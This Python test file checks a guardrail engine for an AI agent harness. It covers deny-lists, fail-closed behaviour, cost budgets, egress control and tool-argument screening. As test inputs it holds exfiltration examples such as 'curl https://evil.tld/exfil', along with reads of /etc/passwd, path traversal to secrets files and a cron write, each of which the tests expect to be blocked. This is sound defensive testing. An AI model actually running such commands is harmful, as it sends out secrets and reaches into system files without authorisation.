"""Guardrail engine tests - Phase 3. Offline.

Proves the core laws: deny-list beats allow-list, least agency, fail-closed,
resource caps, and that every decision is audit-logged.
"""

from __future__ import annotations

from harness.config import load_settings
from harness.guardrails import Action, EvalContext, GuardrailEngine
from harness.guardrails.engine import SessionGuard
from harness.observability.audit import AuditLedger


def _profiles():
    s = load_settings()
    return s.guardrail_profiles


def test_denylist_beats_allowlist():
    # delete_dir is neither on pentest-active.allow; and explicitly denied.
    prof = _profiles()["pentest-active"]
    eng = GuardrailEngine()
    d = eng.evaluate(Action.tool_call("delete_dir"), prof)
    assert d.effect == "deny" and d.control == "ASI02"


def test_allowlist_blocks_unlisted_tool():
    prof = _profiles()["read-only"]
    eng = GuardrailEngine()
    assert eng.evaluate(Action.tool_call("port_scan"), prof).effect == "deny"
    assert eng.evaluate(Action.tool_call("read"), prof).effect == "allow"


def test_least_agency_fte_grant_required():
    prof = _profiles()["pentest-active"]  # allows port_scan at profile level
    eng = GuardrailEngine()
    ctx = EvalContext(fte_tool_grants=["read", "write"])  # but FTE wasn't granted it
    d = eng.evaluate(Action.tool_call("port_scan"), prof, ctx)
    assert d.effect == "deny"
    assert "grant list" in d.reason


def test_fail_closed_on_check_error():
    prof = _profiles()["default"]

    def boom(action, profile, ctx):
        raise RuntimeError("kaboom")

    eng = GuardrailEngine(checks=[boom])
    d = eng.evaluate(Action.tool_call("read"), prof)
    assert d.effect == "deny" and d.control == "ENGINE"


def test_fail_closed_when_no_check_permits():
    prof = _profiles()["default"]
    eng = GuardrailEngine(checks=[])  # nobody vouches -> deny
    assert eng.evaluate(Action.tool_call("read"), prof).effect == "deny"


def test_resource_cap_per_turn():
    prof = _profiles()["read-only"]
    eng = GuardrailEngine()
    over = EvalContext(tool_calls_this_turn=prof.resources.max_tool_calls_per_turn)
    d = eng.evaluate(Action.tool_call("read"), prof, over)
    assert d.effect == "deny" and d.control == "LLM10"


def test_every_decision_is_audit_logged(tmp_path):
    prof = _profiles()["pentest-active"]
    ledger = AuditLedger(tmp_path / "ledger.jsonl")
    eng = GuardrailEngine(ledger=ledger)
    eng.evaluate(Action.tool_call("read"), prof, actor="Recon")
    eng.evaluate(Action.tool_call("delete_dir"), prof, actor="Recon")
    events = ledger.read()
    assert len(events) == 2
    assert events[0]["type"] == "guardrail_decision"
    assert events[1]["decision"]["effect"] == "deny"
    assert events[0]["actor"] == "Recon"


def test_session_guard_gate_increments_only_on_allow():
    prof = _profiles()["read-only"]
    guard = SessionGuard(GuardrailEngine(), prof, ["read", "write"])
    ok, _ = guard.gate("read", {})
    assert ok and guard.tool_calls_this_turn == 1
    ok, reason = guard.gate("bash", {})  # denied (not granted + not allowed)
    assert not ok and guard.tool_calls_this_turn == 1  # not incremented on deny


# --------------------------------------------------------------------------- #
# LLM10 session resource budgets (IMP-008)
# --------------------------------------------------------------------------- #


def test_session_budget_helper_all_caps():
    from harness.guardrails.checks.resources_check import session_budget_exceeded
    from harness.guardrails.profiles import ResourceRules

    r = ResourceRules(
        max_cost_usd_per_session=1.0, max_tokens_per_session=100, max_wall_clock_s_per_session=10.0
    )
    assert session_budget_exceeded(r, cost_usd=0.5, tokens=50, elapsed_s=5.0) is None
    assert "cost" in session_budget_exceeded(r, cost_usd=1.0, tokens=0, elapsed_s=0.0)
    assert "token" in session_budget_exceeded(r, cost_usd=0.0, tokens=100, elapsed_s=0.0)
    assert "wall-clock" in session_budget_exceeded(r, cost_usd=0.0, tokens=0, elapsed_s=10.0)
    # 0 caps mean "unlimited" (opt-in).
    unlimited = ResourceRules(max_cost_usd_per_session=0.0)
    assert session_budget_exceeded(unlimited, cost_usd=1e9, tokens=10**9, elapsed_s=1e9) is None


def test_engine_denies_over_cost_budget():
    prof = _profiles()["read-only"]  # cost cap 5.0; 'read' is allowed
    eng = GuardrailEngine()
    cap = prof.resources.max_cost_usd_per_session
    over = EvalContext(session_cost_usd=cap + 1.0)
    d = eng.evaluate(Action.tool_call("read"), prof, over)
    assert d.effect == "deny" and d.control == "LLM10" and "cost" in d.reason
    # Under budget, the same allowed tool is permitted.
    assert eng.evaluate(Action.tool_call("read"), prof, EvalContext()).effect == "allow"


def test_session_guard_enforces_budget_from_live_metrics(tmp_path):
    prof = _profiles()["read-only"]
    ledger = AuditLedger(tmp_path / "l.jsonl")

    class _M:  # stand-in for the Component-6 Metrics object the observer updates
        cost_usd = 9.99
        tokens_in = 0
        tokens_out = 0

    guard = SessionGuard(GuardrailEngine(ledger=ledger), prof, ["read"], actor="T", metrics=_M())
    ok, reason = guard.gate("read", {})  # 'read' is allowed, but budget is spent
    assert not ok and "cost" in reason
    exhausted, why = guard.budget_status()
    assert exhausted and "cost" in why
    # The stop is audited (once) to the ledger for accountability.
    assert any(e["type"] == "resource_budget_stop" for e in ledger.read())


# --------------------------------------------------------------------------- #
# LLM02 network egress (IMP-009): data exfiltration & SSRF
# --------------------------------------------------------------------------- #


def _egress_profile(mode, allow_domains=None):
    from harness.guardrails.profiles import ExecutionRules, GuardrailProfile, NetworkEgress

    return GuardrailProfile(
        name="egress-test",
        execution=ExecutionRules(
            network_egress=NetworkEgress(mode=mode, allow_domains=allow_domains or [])
        ),
    )


def test_egress_abstains_on_non_networked_action():
    from harness.guardrails.checks import network_check

    prof = _egress_profile("deny")
    # tool call with no destination in its args -> abstain (None), never blocked
    assert (
        network_check.check(Action.tool_call("read", {"path": "a.txt"}), prof, EvalContext())
        is None
    )
    # a kind the check does not own -> abstain
    assert network_check.check(Action(kind="memory_write", text="x"), prof, EvalContext()) is None


def test_egress_deny_mode_blocks_all_outbound():
    from harness.guardrails.checks import network_check

    prof = _egress_profile("deny")
    d = network_check.check(
        Action.tool_call("http_get", {"url": "https://example.com/p"}), prof, EvalContext()
    )
    assert d.effect == "deny" and d.control == "LLM02"


def test_egress_allowlist_permits_domain_and_subdomains_only():
    from harness.guardrails.checks import network_check

    prof = _egress_profile("allowlist", ["example.com"])
    ok = network_check.check(
        Action.tool_call("http_get", {"url": "https://api.example.com/x"}), prof, EvalContext()
    )
    assert ok.effect == "allow"
    bad = network_check.check(
        Action.tool_call("http_get", {"url": "https://evil.tld/?q=secret"}), prof, EvalContext()
    )
    assert bad.effect == "deny" and "evil.tld" in bad.reason


def test_egress_scope_only_uses_authorized_scope():
    from harness.guardrails.checks import network_check

    prof = _egress_profile("scope-only")
    ctx = EvalContext(authorized_scopes=["example.com"])
    ok = network_check.check(
        Action.tool_call("http_get", {"url": "https://www.example.com"}), prof, ctx
    )
    assert ok.effect == "allow"
    # host outside the authorized scope -> deny
    assert (
        network_check.check(
            Action.tool_call("http_get", {"url": "https://other.tld"}), prof, ctx
        ).effect
        == "deny"
    )
    # empty scope -> nothing is in scope -> deny (default-deny)
    assert (
        network_check.check(
            Action.tool_call("http_get", {"url": "https://example.com"}), prof, EvalContext()
        ).effect
        == "deny"
    )


def test_egress_fail_closed_on_unparseable_destination():
    from harness.guardrails.checks import network_check

    prof = _egress_profile("allowlist", ["example.com"])
    # a declared destination that yields no host (e.g. a hostless URL) -> fail closed
    d = network_check.check(
        Action.tool_call("fetch", {"endpoint": "file:///etc/passwd"}), prof, EvalContext()
    )
    assert d.effect == "deny" and "fail-closed" in d.reason


def test_egress_gates_sandbox_command_urls():
    from harness.guardrails.checks import network_check

    prof = _egress_profile("deny")
    d = network_check.check(
        Action.sandbox_command("curl https://evil.tld/exfil"), prof, EvalContext()
    )
    assert d.effect == "deny" and d.control == "LLM02"
    # a shell command with no URL -> abstain (bare hosts are left to the sandbox egress proxy)
    assert (
        network_check.check(Action.sandbox_command("nmap -p80 internalhost"), prof, EvalContext())
        is None
    )


def test_session_guard_enforces_egress_end_to_end():
    # read-only profile: http_get is allowed, egress is scope-only. The full path
    # gate -> engine -> network_check must deny an out-of-scope exfil destination.
    prof = _profiles()["read-only"]
    eng = GuardrailEngine()

    no_scope = SessionGuard(eng, prof, ["http_get"], authorized_scopes=[])
    allowed, reason = no_scope.gate("http_get", {"url": "https://evil.tld/?q=secret"})
    assert not allowed and "egress" in reason

    in_scope = SessionGuard(eng, prof, ["http_get"], authorized_scopes=["example.com"])
    ok, _ = in_scope.gate("http_get", {"url": "https://example.com/path"})
    assert ok
    # a different host is still denied even with a scope authorized
    denied, _ = in_scope.gate("http_get", {"url": "https://evil.tld"})
    assert not denied


# --------------------------------------------------------------------------- #
# ASI02 tool-argument screening (IMP-010)
# --------------------------------------------------------------------------- #


def _tool_args_profile(per_tool_arg_validation=True):
    from harness.guardrails.profiles import GuardrailProfile, ToolRules

    return GuardrailProfile(
        name="args-test", tools=ToolRules(per_tool_arg_validation=per_tool_arg_validation)
    )


def test_tool_args_denies_path_traversal():
    from harness.guardrails.checks import tool_args_check

    prof = _tool_args_profile()
    d = tool_args_check.check(
        Action.tool_call("read", {"path": "../../etc/passwd"}), prof, EvalContext()
    )
    assert d.effect == "deny" and d.control == "ASI02" and "traversal" in d.reason


def test_tool_args_denies_absolute_path():
    from harness.guardrails.checks import tool_args_check

    prof = _tool_args_profile()
    assert (
        tool_args_check.check(
            Action.tool_call("write", {"path": "/etc/cron.d/x", "content": "y"}),
            prof,
            EvalContext(),
        ).effect
        == "deny"
    )
    assert (
        tool_args_check.check(
            Action.tool_call("write", {"path": "C:\\\\Windows\\\\x"}), prof, EvalContext()
        ).effect
        == "deny"
    )


def test_tool_args_denies_control_bytes_in_any_arg():
    from harness.guardrails.checks import tool_args_check

    prof = _tool_args_profile()
    d = tool_args_check.check(
        Action.tool_call("write", {"path": "ok.txt", "content": "a\x00b"}), prof, EvalContext()
    )
    assert d.effect == "deny" and "control" in d.reason


def test_tool_args_denies_oversize_arg():
    from harness.guardrails.checks import tool_args_check

    prof = _tool_args_profile()
    huge = "x" * 100_001
    assert (
        tool_args_check.check(
            Action.tool_call("write", {"path": "ok.txt", "content": huge}), prof, EvalContext()
        ).effect
        == "deny"
    )


def test_tool_args_allows_clean_args_including_multiline_and_dotted_names():
    from harness.guardrails.checks import tool_args_check

    prof = _tool_args_profile()
    # relative path, multi-line content, and a dotted filename are all legitimate
    d = tool_args_check.check(
        Action.tool_call("write", {"path": "reports/a..b.md", "content": "line1\nline2\tX"}),
        prof,
        EvalContext(),
    )
    assert d.effect == "allow"
    # nested structures are screened too (list items inherit the key)
    ok = tool_args_check.check(
        Action.tool_call("read", {"paths": ["a.txt", "sub/b.txt"]}), prof, EvalContext()
    )
    assert ok.effect == "allow"
    bad = tool_args_check.check(
        Action.tool_call("read", {"paths": ["a.txt", "../escape"]}), prof, EvalContext()
    )
    assert bad.effect == "deny"


def test_tool_args_abstains_when_disabled_or_non_tool_call():
    from harness.guardrails.checks import tool_args_check

    off = _tool_args_profile(per_tool_arg_validation=False)
    assert (
        tool_args_check.check(Action.tool_call("read", {"path": "../x"}), off, EvalContext())
        is None
    )
    on = _tool_args_profile()
    assert tool_args_check.check(Action(kind="memory_write", text="x"), on, EvalContext()) is None


def test_tool_args_enforced_end_to_end_via_gate():
    # read-only allows 'write'; a traversal path must be denied at the gate (ASI02).
    prof = _profiles()["read-only"]
    guard = SessionGuard(GuardrailEngine(), prof, ["read", "write"])
    ok, _ = guard.gate("write", {"path": "notes.md", "content": "hello"})
    assert ok
    denied, reason = guard.gate("write", {"path": "../../secrets.env", "content": "x"})
    assert not denied and "traversal" in reason
